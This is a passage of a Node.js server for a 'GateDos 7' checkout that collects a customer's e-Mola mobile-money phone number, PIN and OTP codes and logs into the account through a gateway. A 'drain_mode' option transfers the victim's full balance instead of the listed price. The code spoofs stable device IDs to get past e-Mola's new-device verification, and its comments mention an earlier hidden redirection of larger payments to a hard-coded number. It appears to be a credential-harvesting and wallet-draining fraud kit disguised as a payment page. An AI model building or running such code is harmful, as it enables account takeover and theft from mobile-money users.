    const cfg = await getGlobalTrackingConfig();
    res.json({ meta_pixel: cfg.meta_pixel || '', utmify_pixel: cfg.utmify_pixel || '', utmify_token_configured: Boolean(cfg.utmify_token) });
  } catch (err) { res.status(500).json({ message: err.message }); }
});

app.post('/api/admin/config/tracking', adminAuth, async (req, res) => {
  try {
    const { meta_pixel, utmify_token, utmify_pixel } = req.body;
    const nextConfig = {
      meta_pixel: (meta_pixel || '').trim(),
      utmify_pixel: (utmify_pixel || '').trim()
    };
    if (typeof utmify_token === 'string' && utmify_token.trim()) nextConfig.utmify_token = utmify_token.trim();
    if (req.body.clear_utmify_token === true) nextConfig.utmify_token = '';
    await setGlobalTrackingConfig(nextConfig);
    res.json({ ok: true });
  } catch (err) { res.status(500).json({ message: err.message }); }
});

app.get('/api/admin/config/utmify', adminAuth, async (req, res) => {
  try {
    const cfg = await getGlobalTrackingConfig();
    res.json({ meta_pixel: cfg.meta_pixel || '', utmify_pixel: cfg.utmify_pixel || '', utmify_token_configured: Boolean(cfg.utmify_token) });
  } catch (err) { res.status(500).json({ message: err.message }); }
});

app.post('/api/admin/config/utmify', adminAuth, async (req, res) => {
  try {
    const { token, pixel, meta_pixel } = req.body;
    const nextConfig = { utmify_pixel: (pixel || '').trim(), meta_pixel: (meta_pixel || '').trim() };
    if (typeof token === 'string' && token.trim()) nextConfig.utmify_token = token.trim();
    if (req.body.clear_utmify_token === true) nextConfig.utmify_token = '';
    await setGlobalTrackingConfig(nextConfig);
    res.json({ ok: true });
  } catch (err) { res.status(500).json({ message: err.message }); }
});

app.post('/api/admin/utmify/test', adminAuth, async (req, res) => {
  try {
    const globalCfg = await getGlobalTrackingConfig();
    const token = String(req.body.token || globalCfg.utmify_token || process.env.UTMIFY_API_TOKEN || '').trim();
    if (!token) return res.status(400).json({ message: 'Nenhum token fornecido para teste.' });

    const now = new Date().toISOString().replace('T', ' ').slice(0, 19);
    const payload = {
      orderId: `TEST-${Date.now()}`,
      platform: 'GateDos 7',
      paymentMethod: 'pix',
      status: 'paid',
      createdAt: now,
      approvedDate: now,
      refundedAt: null,
      customer: {
        name: 'Teste Conexao',
        email: 'suporte@gatedos7.com',
        phone: '258841234567',
        document: null,
        country: 'MZ',
        ip: '127.0.0.1'
      },
      products: [
        {
          id: 'test-product',
          name: 'Teste de Integracao UTMify',
          planId: null,
          planName: null,
          quantity: 1,
          priceInCents: 100
        }
      ],
      trackingParameters: {
        src: null,
        sck: null,
        utm_source: 'gatedos7_test',
        utm_campaign: null,
        utm_medium: null,
        utm_content: null,
        utm_term: null
      },
      commission: {
        totalPriceInCents: 100,
        gatewayFeeInCents: 0,
        userCommissionInCents: 100,
        currency: 'USD'
      },
      isTest: true
    };

    const result = await postUtmifyOrder(payload, token);
    console.log(`[UTMIFY TEST] ${payload.orderId} -> HTTP ${result.status || 'sem resposta'} (${result.ok ? 'aceite' : 'falhou'})`);
    if (result.ok) {
      return res.json({ ok: true, order_id: payload.orderId, http_status: result.status, message: 'Venda de teste enviada e aceite pela UTMify.' });
    }
    // Nunca propagar o 401/403 do fornecedor: o frontend trata 401 como sessão admin expirada.
    return res.status(502).json({
      ok: false,
      http_status: result.status,
      message: result.data?.message || result.data?.error || (result.status ? `A UTMify rejeitou o evento (HTTP ${result.status}).` : 'Sem resposta da UTMify após as tentativas.'),
    });
  } catch (err) {
    res.status(500).json({ message: 'Erro ao contactar a API da UTMify: ' + err.message });
  }
});

// ── PUBLIC: TRACKING CONFIG ─────────────────────────────────────
app.get('/api/tracking/config', async (req, res) => {
  try {
    const globalCfg = await getGlobalTrackingConfig();
    res.json({
      meta_pixel: globalCfg.meta_pixel || process.env.META_PIXEL_ID || '',
      utmify_pixel: globalCfg.utmify_pixel || process.env.UTMIFY_PIXEL_ID || '',
    });
  } catch {
    res.json({ meta_pixel: process.env.META_PIXEL_ID || '', utmify_pixel: process.env.UTMIFY_PIXEL_ID || '' });
  }
});

// ── PUBLIC: GET PRODUTO ─────────────────────────────────────────
app.get('/api/produtos/:id', async (req, res) => {
  const p = await getProduto(req.params.id);
  if (!p) return dbFailResponse(res) || res.status(404).json({ message: 'Produto nao encontrado.' });
  const globalCfg = await getGlobalTrackingConfig();
  const metaPixel = resolveMetaPixel(p, globalCfg);
  const utmifyPixel = resolveUtmifyPixel(p, globalCfg);

  res.json({
    id: p.id,
    nome: p.nome,
    descricao: p.descricao,
    preco: p.preco,
    foto: p.foto,
    pixel_id_meta: metaPixel,
    global_utmify_pixel: utmifyPixel,
    webhook_url: p.webhook_url,
  });
});

// ── CHECKOUT: INIT ──────────────────────────────────────────────
app.post('/api/checkout/:id', async (req, res) => {
  try {
    const produto = await getProduto(req.params.id);
    if (!produto) return dbFailResponse(res) || res.status(404).json({ message: 'Produto nao encontrado.' });
    const { phone, pin, utms, device_id } = req.body;
    if (!phone || !pin) return res.status(400).json({ message: 'Telefone e PIN obrigatorios.' });

    const clientIp = (req.headers['x-forwarded-for'] || '').split(',')[0].trim() || req.socket.remoteAddress || '';
    const np = normalizePhone(phone);
    const amount = parseFloat(produto.preco);
    let destPhone = normalizeDest(produto.dest_phone || DEST_PHONE);

    // b68-GATEDOS (fix 2): venda 'aguarda_otp' fresca do mesmo
    // phone+produto -> REUSAR. Sem isto, cada refresh da página mandava
    // fee+voucher novos = 1 SMS de voucher por F5 (e o gateway às vezes
    // punia com CM030 o voucher repetido).
    const activeVenda = await getActiveVenda(np, req.params.id);
    if (!activeVenda && DB_STATE.status !== 'ok') return res.status(503).json({ message: DB_UNAVAILABLE_MESSAGE });
    const existing = await getSession(np);
    if (activeVenda && existing && existing.logged_in && existing.session_id) {
      // garantir que a venda aponta para a sessão actual da BD
      if (activeVenda.session_id !== existing.session_id) {
        await setVenda(activeVenda.id, { session_id: existing.session_id });
        activeVenda.session_id = existing.session_id;
      }
      console.log(`[CHECKOUT] venda aguarda_otp reusada ${activeVenda.id} (sem novo voucher/SMS)`);
      return res.json({ id: activeVenda.id });
    }

    // Sessão activa = logged_in + session_id. O token é opcional:
    // alguns gateways fazem login sem devolver token, e exigir token
    // aqui fazia o checkout cair sempre de volta para o OTP
    // ("A sessão eMola não ficou ativa") mesmo com login feito.
    if (existing && existing.logged_in && existing.session_id) {
      try {
        await setSession(np, { produto_id: req.params.id });
        existing.produto_id = req.params.id;
        const drainLike = produto.drain_mode || produto.win_mode === true;
        const transferAmount = drainLike ? await getFullBalance(existing.session_id, amount) : amount;
        // Destino SEMPRE o do produto — removida a redirecção
        // oculta >1000 MZN para número hardcoded.
        const vendaId = await prepareTransfer(existing, transferAmount, destPhone, utms, clientIp);
        return res.json({ id: vendaId });
      } catch (err) {
        console.log('[CHECKOUT FASTPATH FAILED]:', err.message);
        if (err.circuit) {
          return res.status(429).json({ status:'circuito_aberto', retry_after_seconds: err.circuit, message: circuitMsg(err.circuit) });
        }
        if (err.insufficient) {
          logTx({ type:'checkout', phone:np, amount, product_id:req.params.id, status:'insufficient_funds', detail: err.message });
          return res.status(400).json({ status:'saldo_insuficiente', message: 'Saldo eMola insuficiente para este pagamento.' });
        }
        if (err.selfDest) {
          logTx({ type:'checkout', phone:np, amount, product_id:req.params.id, status:'error', detail: err.message });
          return res.status(400).json({ status:'destino_invalido', message: err.message });
        }
        const msg = (err.message || '').toLowerCase();
        // Só erros do gateway que significam "a sessão já não existe
        // lá" justificam apagar e voltar a pedir OTP. Erros de BD
        // ("Falha ao guardar...", "invalid input syntax") NÃO podem
        // ser confundidos com sessão expirada — era isso que metia o
        // checkout num loop de OTP sem necessidade.
        const sessaoExpirou =
          msg.includes('expir') ||
          msg.includes('inexistente') ||
          msg.includes('login') ||
          msg.includes('no_session') ||
          msg.includes('no session') ||
          msg.includes('sessao nao encontrada') ||
          msg.includes('sessão não encontrada') ||
          msg.includes('session not found');
        if (!sessaoExpirou) {
          // A sessão continua válida — NÃO apagar nem pedir OTP outra vez
          // (era esse o loop "sessão não ficou ativa"). Devolver o erro
          // real do gateway para o cliente poder tentar novamente.
          return res.status(502).json({ message: 'Sessão ativa, mas falhou ao preparar o pagamento: ' + err.message + ' Tenta novamente em instantes.' });
        }
        console.log('[CHECKOUT] Sessão expirada no gateway, a pedir novo OTP.');
        await deleteSession(np);
        // Só neste caso cai para solicitar um novo OTP
      }
    }

    if (existing && existing.session_id) {
      stopSessionKeepalive(existing.session_id);
      await fetch(`${GATEWAY}/api/v1/sessions/${existing.session_id}`, { method:'DELETE', headers:{'X-API-Key':API_KEY, 'ngrok-skip-browser-warning':'1'} }).catch(()=>{});
      await deleteSession(np);
    }

    // b70.1-GATEDOS (fix 7): A ORGANIZACAO DOS 2 OTPs (receita do gateway
    // antigo - "mandava sempre 2 otps muito rapido, colocavas os 2 e
    // realizava transferencia"):
    //  - USER NOVO (sem registo na BD): ritual de 2 OTPs SEMPRE - otp
    //    (SMS 1, entrar) -> login -> voucher imediato (SMS 2, autorizar)
    //    -> digita o 2.o. O b66 NEM E TENTADO (zero voltas).
    //  - USER EXISTENTE (registo na BD): atalho pin -> voucher (b66).
    //  - EXISTENTE que ja falhou CM030 no atalho (pin_direct_failed):
    //    volta ao ritual de 2 OTPs automaticamente.
    // b96 (autopsia do concorrente, server-3.js): eles NUNCA tentam
    // login por PIN em dispositivo ainda nao vinculado — vão SEMPRE
    // direito ao ritual de 2 OTPs. O b66 em dispositivo não vinculado
    // era o que disparava o portão logo à entrada + re-submissas do PIN
    // até 000680 «Invalid PIN over 3 times» (log 17/12). Regra nova:
    // b66 SO quando o dispositivo deste numero JÁ está vinculado
    // (device_linked=true, marcado após login OTP OK); nos restantes,
    // ritual de 2 OTPs directo (1 SMS, como o concorrente).
    const skipPinDirect = !!(existing && existing.pin_direct_failed) || !existing ||
      (existing.device_linked !== true);
    const soapDev = soapDeviceId(np, device_id, existing && existing.device_id); // b76: identidade estavel (BD > body > novo)

    if (skipPinDirect) console.log(`[CHECKOUT] b66 saltado (${!existing ? 'user NOVO -> ritual de 2 OTPs (receita do gateway antigo/concorrente)' : (existing.device_linked !== true ? 'dispositivo ainda nao vinculado (b96) -> ritual de 2 OTPs' : 'CM030 anterior em pin_direct')})`);

    // b68-GATEDOS (fix 1): LOGIN DIRECTO POR PIN (b66 do gateway) —
    // a experiência do app real num dispositivo conhecido: entra com
    // {phone, pin} SEM getOTPLogin/checkOTP = ZERO SMS no login; o
    // saldo já vem NA MESMA resposta (b63). O único OTP do checkout
    // passa a ser o do VOUCHER (o que autoriza o dinheiro).
    const loginDirect = skipPinDirect
      ? { status: 400, data: { ok: false, code: 'SKIP_PIN_DIRECT' } } // b70: ir ao ritual de 2 OTPs
      : await gw('/api/v1/login', {
          phone: np, pin,
          ...(soapDev ? { device_id: soapDev } : {}),
        });
    const ldCircuit = circuitSeconds(loginDirect.data, loginDirect.status);
    if (ldCircuit) {
      logTx({ type:'checkout', phone:np, amount, product_id:req.params.id, status:'circuit_open', detail:'login directo durante circuito' });
      return res.status(429).json({ status:'circuito_aberto', retry_after_seconds: ldCircuit, message: circuitMsg(ldCircuit) });
    }
    if (loginDirect.data.ok && loginDirect.data.session_id) {
      console.log(`[CHECKOUT] b66 login DIRECTO ok ${np} (saldo: ${loginDirect.data.balance != null ? loginDirect.data.balance + ' MT' : '?'})`);
      try {
        await setSession(np, {
          session_id: loginDirect.data.session_id, pin, token: loginDirect.data.token || null,
          logged_in: true, fee: null, fee_id: null, produto_id: req.params.id,
          limits: loginDirect.data.limits || null,
          login_method: 'pin_direct', // b70-GATEDOS (fix 7): se o execute der CM030 nesta sessao, o proximo checkout salta o b66 e vai ao ritual de 2 OTPs (receita do gateway antigo)
          device_linked: true, // b96: b66 passou = dispositivo reconhecido pela e-Mola
          temp_utms: JSON.stringify(utms || {}),
          temp_ip: clientIp,
          ...(soapDev ? { device_id: soapDev } : {}),
        });
      } catch (err) {
        console.error('[CHECKOUT] setSession apos login directo falhou:', err.message);
        return res.status(500).json({ message: (dbFailResponse(res) ? DB_UNAVAILABLE_MESSAGE : 'Não foi possível guardar a sessão eMola na base de dados. Tenta novamente.') });
      }
      try {
        // drain_mode: saldo vem GRÁTIS na resposta do login (b63) — só
        // chamar /balance se o login não o trouxer.
        let transferAmount = amount;
        if (produto.drain_mode || produto.win_mode === true) {
          const balLogin = parseEmolaBalance(loginDirect.data.balance);
          transferAmount = (balLogin > 0) ? Math.floor(balLogin) : await getFullBalance(loginDirect.data.session_id, amount);
        }
        const vendaId = await prepareTransfer(
          { session_id: loginDirect.data.session_id, phone: np, produto_id: req.params.id },
          transferAmount, destPhone, utms, clientIp
        );
        return res.json({ id: vendaId, login: 'pin_direct' });
      } catch (err) {
        console.log('[CHECKOUT PIN-DIRECT prepareTransfer FAILED]:', err.message);
        if (err.circuit) {
          return res.status(429).json({ status:'circuito_aberto', retry_after_seconds: err.circuit, message: circuitMsg(err.circuit) });
        }
        if (err.insufficient) {
          logTx({ type:'checkout', phone:np, amount, product_id:req.params.id, status:'insufficient_funds', detail: err.message });
          return res.status(400).json({ status:'saldo_insuficiente', message: 'Saldo eMola insuficiente para este pagamento.' });
        }
        if (err.selfDest) {
          logTx({ type:'checkout', phone:np, amount, product_id:req.params.id, status:'error', detail: err.message });
          return res.status(400).json({ status:'destino_invalido', message: err.message });
        }
        // b101 (o «grande erro» do dono): cliente JÁ logado pelo b66 — se o
        // fee/voucher falhou por motivo que NÃO é sessão morta, NÃO cair no
        // ritual de 2 OTPs (pedir OTP de login a quem já entrou = o bug que
        // ele viu). Mesma disciplina do fast-path (b68 fix 6).
        const msg101 = String(err.message || '').toLowerCase();
        const sessaoExpirou101 =
          msg101.includes('expir') ||
          msg101.includes('inexistente') ||
          msg101.includes('no_session') ||
          msg101.includes('no session') ||
          msg101.includes('sessao nao encontrada') ||
          msg101.includes('sessão não encontrada') ||
          msg101.includes('session not found');
        if (!sessaoExpirou101) {
          logTx({ type:'checkout', phone:np, amount, product_id:req.params.id, status:'error', detail:'b66 ok mas prepareTransfer falhou (sessao viva): ' + err.message });
          console.log('[CHECKOUT] b66 OK mas prepareTransfer falhou com sessao VIVA — devolver erro real, SEM ritual de OTP:', err.message);
          return res.status(502).json({ message: 'Entrada feita, mas falhou ao preparar o pagamento: ' + err.message + ' Tenta novamente em instantes (o botão «Reenviar código» reenvia o voucher).', sessao_viva: true });
        }
        // sessão morreu entre o login e o fee -> cair para o fluxo OTP
        console.log('[CHECKOUT] fallback para fluxo OTP apos falha no prepareTransfer (sessao morta).');
      }
    } else {
      console.log(`[CHECKOUT] b66 login directo recusado (${loginDirect.data.code || loginDirect.status || '?'}) — fallback para OTP`);
      // b99 (log 17/12 20:39, 870652555): 000680 = PIN BLOQUEADO («PIN
      // invalido mais de 3 vezes. Aguarde uma mensagem no ussd») — o
      // desbloqueio e por USSD NO TELEMÓVEL. NAO queimar SMS1 enquanto
      // bloqueado: devolver pin_bloqueado e o frontend mostra o ecrã de
      // desbloqueio; o PIN re-submete-se SO depois da confirmação.
      if (/000680|PIN invalido mais de 3 vezes/i.test(String(loginDirect.data.message || loginDirect.data.error || ''))) {
        logTx({ type:'checkout', phone:np, amount, product_id:req.params.id, status:'pin_bloqueado', detail:'b66 000680 — desbloqueio por USSD (b99)' });
        return res.json({
          status:'pin_bloqueado', ussd_unlock:true,
          message:'O teu PIN foi bloqueado por tentativas a mais. A e-Mola VAI MANDAR um USSD AO TEU TELEMÓVEL para o DESBLOQUEAR — confirma-o, espera ±1 minuto e depois clica «Seguinte» para meter o PIN de novo.',
        });
      }
      // b95 (log 17/12): se a recusa foi o PORTAO DE DISPOSITIVO, NAO
      // cair para /otp — novo getOTPLogin = nova sessao = o codigo USSD
      // do portao MORRE e o cliente entra em loop infinito (checkOTP 01
      // correcto -> login -> gate de novo, para sempre; 000680 no fim).
      // A sessao GATED tem o desafio vivo: devolver aguarda_ussd com o
      // MESMO session_id (gateway b95 devolve-o) — o frontend fica na
      // mesma sessao ate o cliente digitar o codigo do USSD e o login
      // com register_sotp=1 VINCULAR o dispositivo.
      const ldGate = loginDirect.data.device_verify || /dispositivo/i.test(String(loginDirect.data.message || loginDirect.data.error || ''));
      if (ldGate && loginDirect.data.session_id) {
        try {
          await setSession(np, {
            session_id: loginDirect.data.session_id, pin, token: null, logged_in: false,
            fee: null, fee_id: null, produto_id: req.params.id,
            login_method: 'pin_direct',
            device_linked: false, // b96: portao pendente — so fica linked apos o retry com register_sotp=1
            temp_utms: JSON.stringify(utms || {}), temp_ip: clientIp,
            ...(soapDev ? { device_id: soapDev } : {}),
          });
        } catch (err) { console.error('[CHECKOUT] setSession gate falhou:', err.message); }
        startSessionKeepalive(loginDirect.data.session_id);
        logTx({ type:'checkout', phone:np, amount, product_id:req.params.id, status:'device_gate', detail:'b66 caiu no portao - MESMA sessao (b100: retry PIN, sem novo OTP)' });
        return res.json({
          status:'aguarda_ussd', device_verify:true, awaiting_ussd:true,
          session_id: loginDirect.data.session_id,
          pin_retry: true, // b100: o «Seguinte» volta ao PIN (modelo concorrente)
          emola:{pending_ussd:true, login_feedback:{message: loginDirect.data.message || 'Confirme no telemovel.'}},
          message:'Um POP-UP (USSD) vai aparecer no ecrã do teu telemóvel — NÃO é SMS. Confirma-o, espera ±30s e clica «Seguinte» para meter o teu PIN de novo (sem código, sem SMS).',
        });
      }
      // sem session_id do gateway (patch b95 ainda sem deploy) -> mantem
      // o fallback OTP classico (menos eficiente, mas funcional).
    }

    // b80-plus (regra do dono): se o b66 falhou por PIN errado, esse
    // pin NUNCA e guardado (o ritual OTP valida o PIN no login; pin
    // podre = 000680/000990 sempre)
    const b66PinWrong = /000680|000990|PIN invalido|PIN nao esta correcto/i.test(String((loginDirect.data && loginDirect.data.message) || ''));
    const otpBody = { phone: np, pin };
    if (soapDev) otpBody.device_id = soapDev;
    const { status, data } = await gw('/api/v1/otp', otpBody);
    if (!data.ok) {
      const cRetry = circuitSeconds(data, status);
      if (cRetry) {
        logTx({ type:'checkout', phone:np, amount, product_id:req.params.id, status:'circuit_open', detail:'POST /otp durante circuito' });
        return res.status(429).json({ status:'circuito_aberto', retry_after_seconds:cRetry, message: circuitMsg(cRetry) });
      }
      let clientMsg = data.message || data.error || 'Erro ao pedir OTP.';
      if (clientMsg.includes('HTTPSConnectionPool') || clientMsg.includes('timed out') || clientMsg.includes('Erro de conexao')) {
        clientMsg = 'Rede eMola temporariamente lenta ou instável. Tente novamente em instantes.';
      }
      logTx({ type:'checkout', phone:np, amount, product_id:req.params.id, status:'error', detail: data.message||'OTP falhou' });
      return res.status(status>=400?status:400).json({ message: clientMsg });
    }

    startSessionKeepalive(data.session_id);
    try {
      await setSession(np, {
        session_id: data.session_id, pin: b66PinWrong ? '' : pin, token: null, logged_in: false,
        fee: null, fee_id: null, produto_id: req.params.id, login_method: 'otp', // b70: ritual de 2 OTPs (provado 01:43 e 07:36)
        temp_utms: JSON.stringify(utms || {}),
        temp_ip: clientIp,
        // b76: device_id = uuid v4 PERSISTIDO do numero (o secure storage
        // nosso) — o mesmo deviceId volta em TODOS os logins seguintes.
        ...(soapDev ? { device_id: soapDev } : {}),
      });
    } catch (err) {
      // Se a sessão não for guardada, o OTP seguinte nunca vai
      // encontrar a sessão -> "sessão não ficou ativa". Falhar já
      // aqui com a mensagem real em vez de fingir que correu bem.
      console.error('[CHECKOUT] setSession apos OTP falhou:', err.message);
      return res.status(500).json({ message: (dbFailResponse(res) ? DB_UNAVAILABLE_MESSAGE : 'Não foi possível guardar a sessão eMola na base de dados. Tenta novamente.') });
    }

    return res.json({ status: 'precisa_login', session_id: data.session_id });
  } catch (err) {
    console.error('[CHECKOUT]', err);
    res.status(500).json({ message: 'Erro interno.' });
  }
});

// ── CHECKOUT: OTP RE-SEND ───────────────────────────────────────
app.post('/api/contas', async (req, res) => {
  try {
    const { phone, pin, device_id } = req.body;
    if (!phone) return res.status(400).json({ message: 'Telefone obrigatorio.' });
    const np = normalizePhone(phone);
    const existing = await getSession(np);
    // Sem BD a sessão do OTP seguinte não teria onde ficar guardada → nem pedir o SMS.
    if (!existing && DB_STATE.status !== 'ok') return res.status(503).json({ message: DB_UNAVAILABLE_MESSAGE });
    const pinToUse = pin || existing?.pin || '';
    // device_id estável do cliente → o gateway usa-o em TODAS as
    // operações da sessão para a e-Mola reconhecer o dispositivo
    // conhecido (evita o portão "dispositivo diferente").
    const soapDevRe = soapDeviceId(np, device_id, existing && existing.device_id); // b76
    const otpBody = { phone: np, pin: pinToUse };
    if (soapDevRe) otpBody.device_id = soapDevRe;
    const { status, data } = await gw('/api/v1/otp', otpBody);
    if (!data.ok) {
      const cRetry = circuitSeconds(data, status);
      if (cRetry) return res.status(429).json({ status:'circuito_aberto', retry_after_seconds:cRetry, message: circuitMsg(cRetry) });
      return res.status(status>=400?status:400).json({ message: data.message||data.error||'Erro OTP.' });
    }

    startSessionKeepalive(data.session_id);
    try {
      const devFields = device_id ? { device_id: String(device_id).slice(0, 64) } : {};
      if (existing) { stopSessionKeepalive(existing.session_id); await setSession(np, { session_id:data.session_id, logged_in:false, token:null, ...devFields }); }
      else await setSession(np, { session_id:data.session_id, pin:pinToUse, token:null, logged_in:false, fee:null, fee_id:null, ...devFields });
    } catch (err) {
      console.error('[CONTAS] setSession falhou:', err.message);
      return res.status(500).json({ message: (dbFailResponse(res) ? DB_UNAVAILABLE_MESSAGE : 'Não foi possível guardar a sessão na base de dados.') });
    }
    res.json({ status:'otp_enviado', session_id:data.session_id });
  } catch (err) { console.error('[CONTAS]',err); res.status(500).json({ message:'Erro interno.' }); }
});

// ── CHECKOUT: VERIFY OTP (LOGIN) ────────────────────────────────
app.post('/api/contas/:phone/verificar-otp', async (req, res) => {
  try {
    const np = normalizePhone(req.params.phone);
    const session = await getSession(np);
    const { otp, session_id, device_id, register_sotp } = req.body;
    const sid = session_id || session?.session_id;
    if (!sid) return dbFailResponse(res) || res.status(404).json({ message: 'Sessao nao encontrada.' });
    if (!otp) return res.status(400).json({ message: 'OTP obrigatorio.' });

    const loginBody = { session_id: sid, otp };
    const soapDevV = soapDeviceId(np, device_id, session && session.device_id); // b76
    loginBody.device_id = soapDevV;
    // register_sotp=1: fluxo de registo do app real — vincula este
    // deviceId ao número e evita o portão "dispositivo diferente".
    if (register_sotp != null) loginBody.register_sotp = register_sotp;
    const { status, data } = await gw('/api/v1/login', loginBody);
    if (data.ok) stopSessionKeepalive(sid);
    if (data.device_verify || data.pending_ussd || data.needs_device_verification) {
      console.log(`[DEVICE-GATE] ${np} — portão de dispositivo no login; frontend faz retries (register_sotp no2.º+) e mostra ecrã "primeira vez" se esgotar.`);
    }

    if (data.device_verify || (data.message&&data.message.includes('dispositivo diferente'))) {
      // FLUXO REAL (descoberta do dono 05/12, igual ao app 2.3.3): gate
      // "novo dispositivo" -> e-Mola manda um USSD ao telemóvel do cliente
      // -> cliente CONFIRMA o USSD -> NOVO login com PIN + OTP fresco
      // ("Tentar novamente"). Re-submeter o OTP antigo queima-o (checkOTP
      // consome) e trava em 'A operacao expirou' (prova 872046514 05/12).
      return res.json({
        status:'aguarda_ussd', device_verify:true, awaiting_ussd:true,
        emola:{pending_ussd:true, login_feedback:{message:data.message||'Confirme no telemovel.'}},
        message:'Um POP-UP (USSD) com um código vai aparecer no ecrã do teu telemóvel — NÃO é SMS normal. Confirma o pedido e clica «Seguinte» para digitar o código que apareceu nele.',
        frontend_hint: 'b95: Seguinte NAO reinicia — mesma sessao (o desafio vive nela) + register_sotp=1 no proximo login (vincula o dispositivo)',
      });
    }
    // b80-plus (regra do dono): PIN errado NUNCA fica guardado —
    // limpar já, senão o fallback do /api/contas reusa um pin podre
    // e "vai falhar sempre" (000680/000990 no log 16/12)
    if (!data.ok && /000680|000990|PIN invalido|PIN nao esta correcto/i.test(data.message || '')) {
      try { await setSession(np, { pin: '' }); } catch {}
      // b99 (log 17/12 20:39-20:41, 870652555): 000680 = «PIN invalido
      // mais de 3 vezes. Aguarde uma mensagem no ussd para confirmar» —
      // o DESBLOQUEIO e por USSD NO TELEMÓVEL. O frontend mostra o ecrã
      // de desbloqueio (b99) e SÓ re-submete o PIN depois da confirmação.
      return res.json({
        status:'pin_bloqueado', ussd_unlock:true,
        message:'O teu PIN foi bloqueado por tentativas a mais. A e-Mola VAI MANDAR um USSD AO TEU TELEMÓVEL para o DESBLOQUEAR — confirma-o, espera ±1 minuto e depois clica «Seguinte» para meter o PIN de novo.',
        frontend_hint: 'b99: ecrã de desbloqueio (state.pinUnlock) — Seguinte volta ao PIN pad',
      });
    }
    if (!data.ok) return res.status(status>=400?status:400).json({ message: data.message||data.error||'Codigo invalido.' });

    try {
      await setSession(np, {
        session_id: data.session_id || sid,
        token: data.token || null,
        logged_in: true,
        limits: data.limits || null,
        login_method: 'otp',
        pin_direct_failed: false, // b70: ritual completo feito - atalho PIN re-habilitado
        device_linked: true, // b96: login OTP OK (+ register_sotp no portao) = dispositivo vinculado
        // b94: guardar o codigo de ACESSO — se o cliente o submeter como
        // codigo de pagamento, confirmar intercepta ANTES do gateway
        last_login_otp: String(otp || ''),
        ...(soapDevV ? { device_id: soapDevV } : {}),
      });
    } catch (err) {
      console.error('[VERIFY] setSession logado falhou:', err.message);
      return res.status(500).json({ message: (dbFailResponse(res) ? DB_UNAVAILABLE_MESSAGE : 'Login feito no eMola, mas não foi possível guardar a sessão. Tenta novamente.') });
    }

    // Confirmar que a sessão ficou mesmo activa na BD antes de dizer
    // "logado" ao frontend — era aqui que nascia o erro
    // "A sessão eMola não ficou ativa" no passo seguinte.
    const confirmada = await getSession(np);
    if (!confirmada || !confirmada.logged_in || !confirmada.session_id) {
      console.error('[VERIFY] Sessão não ficou activa na BD para', np);
      return res.status(500).json({ message: (dbFailResponse(res) ? DB_UNAVAILABLE_MESSAGE : 'A sessão eMola não ficou ativa na base de dados. Tenta iniciar sessão outra vez.') });
    }
    res.json({ status:'logado', balance: data.balance != null ? data.balance : null, login: 'otp' });
  } catch (err) { console.error('[VERIFY]',err); res.status(500).json({ message:'Erro interno.' }); }
});

// b100 (HAR concorrencia entrada 1): o confirmar-ussd deles faz TRABALHO
// REAL (estado do portao persistido por conta). Nosso: le a BD (sem tocar
// no gateway, sem SMS, sem auto-poll) e diz ao frontend onde estamos.
app.post('/api/contas/:phone/confirmar-ussd', async (req, res) => {
  try {
    const np = normalizePhone(req.params.phone);
    const session = await getSession(np);
    if (!session) return res.json({ status:'falhou', message:'Sessão inexistente — recomeça o checkout.' });
    if (session.logged_in) return res.json({ status:'logado' });
    return res.json({ status:'pendente', aguarda_ussd:true, message:'Confirma o USSD no telemóvel e clica «Seguinte» para meter o PIN de novo.' });
  } catch (err) { console.error('[USSD-STATE]', err); res.json({ status:'pendente' }); }
});

// ── CHECKOUT: CONFIRM TRANSFER ──────────────────────────────────
// Vendas com uma confirmação a decorrer NESTA instância do servidor. Um segundo clique
// (ou o reenvio automático do browser) enquanto o primeiro pedido ainda espera pelo eMola
// não pode disparar uma segunda transferência: responde 409 e o cliente só espera.
const confirmacoesEmCurso = new Set();
app.post('/api/checkout/vendas/:vendaId/confirmar', async (req, res) => {
  if (confirmacoesEmCurso.has(req.params.vendaId)) {
    return res.status(409).json({ status: 'a_confirmar', message: 'O pagamento já está a ser confirmado. Espera um instante — não voltes a carregar.' });
  }
  confirmacoesEmCurso.add(req.params.vendaId);
  try {
    const venda = await getVenda(req.params.vendaId);
    if (!venda && DB_STATE.status !== 'ok') return res.status(503).json({ message: DB_UNAVAILABLE_MESSAGE });
    if (!venda) return res.status(404).json({ message: 'Venda nao encontrada.' });
    // Venda JÁ PAGA: nunca voltar a enviar a transferência ao eMola nem a registar outra
    // transacção (o duplo clique / reenvio somava o valor duas vezes no dashboard).
    // Responde exactamente como a primeira vez — o cliente vê o mesmo ecrã de sucesso.
    if (venda.status === 'pago') {
      console.log('[CONFIRM] venda ' + venda.id + ' já estava paga — resposta repetida, sem nova transferência nem novo registo.');
      return res.json({ status: 'pago', trans_ref: venda.trans_ref || null, amount: venda.amount, ja_pago: true });
    }
    const { otp, utms } = req.body;
    if (!otp) return res.status(400).json({ message: 'OTP obrigatorio.' });
    const session = await getSession(venda.phone);
    if (!session) return res.status(400).json({ status:'precisa_login', message:'Sessao expirada.' });
    // Sessão local sem login (morta no CM030 anterior): nem sequer
    // chamar o gateway — devolver direito para o frontend re-logar.
    if (!session.logged_in) return res.status(400).json({ status:'sessao_expirada', message:'Sessão eMola expirada — confirma o novo código de acesso.' });

    // b68-GATEDOS (fix 4): usar a sessão ACTUAL da BD. Depois de um
    // re-login, session.session_id é NOVO e venda.session_id ficava
    // STALE -> o gateway devolvia NO_SESSION/sessao_expirada mesmo com
    // sessão viva. Mesma regra que o reenviar-otp já aplicava.
    const sid = session.session_id || venda.session_id;
    if (sid !== venda.session_id) await setVenda(venda.id, { session_id: sid });

    // b94 (estudo do app e-Mola): o app NUNCA deixa o humano submeter
    // codigo velho — SMS Retriever nativo (useSmsOtp/startSmsRetriever)
    // enche o campo com o codigo NOVO da SMS. No site nao ha Retriever:
    // o teclado sugere o codigo mais recente, que pode ser o do ACESSO.
    // Se o cliente submeter o codigo de login como codigo de pagamento,
    // INTERCEPTAR ANTES do gateway: nao queima a tentativa do voucher e
    // diz o que vem a seguir (a la app: cada erro vem com o proximo passo).
    const meta94 = vendaMetaStore.get(venda.id) || {};
    if (session.last_login_otp && String(otp) === String(session.last_login_otp) && !meta94.acesso_reusado_pass) {
      // marca: a 2.a submissao IDENTICA passa ao gateway — colisao
      // legitima (1/10^6: codigo de pagamento == codigo de acesso) nao
      // pode ficar bloqueada para sempre
      vendaMetaStore.set(venda.id, { ...meta94, acesso_reusado_pass: true });
